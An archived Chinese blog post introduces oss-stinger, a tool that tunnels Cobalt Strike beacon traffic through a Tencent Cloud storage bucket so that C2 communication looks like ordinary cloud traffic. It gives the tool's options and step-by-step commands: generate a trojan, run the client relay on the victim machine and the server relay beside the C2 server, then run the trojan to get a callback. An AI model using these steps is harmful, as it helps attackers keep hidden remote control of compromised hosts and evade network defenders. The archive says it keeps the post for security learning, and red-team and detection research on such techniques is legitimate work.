---
title: ⑨BIE » oss-stinger/腾讯云OSS上线工具
author: 9bie
blog_name: ⑨BIE
blog_url: https://9bie.org/
source_url: https://9bie.org/index.php/archives/961
published_at: '2027-01-01'
archived_at: '2027-01-01'
category: 99-uncategorized
tags:
- cs
- 上线
summary: 前言项目地址：9bie/oss-stinger前有云函数，域前置，辣么现在当然也要整个oss上线辣。然而实际整出来，优势也没想象中的辣么大，可能唯一优点就是部署方便？原理很简单，直接就是一个ht...
license: 版权归原作者所有
content_hash: sha256:bb86d97f815f601c12c349dcb0f00d348d810499eff15bfc38450578a44add58
---

> **原文标题**：⑨BIE » oss-stinger/腾讯云OSS上线工具
> **作者 / 博客**：9bie（[⑨BIE](https://9bie.org/)）
> **原文链接**：<https://9bie.org/index.php/archives/961>
> **发布日期**：2027-01-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

项目地址：[9bie/oss-stinger](https://github.com/9bie/oss-stinger)

前有云函数，域前置，辣么现在当然也要整个oss上线辣。然而实际整出来，优势也没想象中的辣么大，可能唯一优点就是部署方便？

原理很简单，直接就是一个http中继，本地起一个http，然后把cs的上线地址设置为本地，然后另外一头，再服务器部署一个获取器，把oss上客户端发来的http请求下载回来，转发给cs服务器，然后拿到cs服务器的请求，再转发到oss上给客户端，然后客户端再转发给cs beacon，就完事了。

# 如何使用

```
.\oss-stinger.exe
  -address string
        监听地址或者目标地址，格式：127.0.0.1:8080
  -id string
        输入你的腾讯云SecretID
  -key string
        输入你的腾讯云SecretKey
  -mode string
        client/server 二选一
  -url string
        输入你腾讯云OSS桶的url地址
```

首先，现在cs生成一个http的listen，并把host都改成127.0.0.1，然后生成木马

![1.jpg](./images/01.webp)

**然后再把Host改会公网IP(这步很重要)**

然后去腾讯云，申请一个oss桶。拿到URL

![2.jpg](./images/02.webp)

然后再去 `https://console.cloud.tencent.com/cam/capi` 拿到SecretKey和SecretID。

然后就可以使用我们的工具了，先在客户机上起一个转发器，使用命令

```
oss-stinger.exe -mode client -url oss桶的url地址 -address 127.0.0.1:端口 -id 腾讯云SecretID -key 腾讯云SecretKey
```

然后服务器运行

```
oss-stinger.exe -mode server -url oss桶的url地址 -address 127.0.0.1:端口 -id 腾讯云SecretID -key 腾讯云SecretKey
```

然后在客户机双击你的木马，就能上线了

![3.jpg](./images/03.webp)
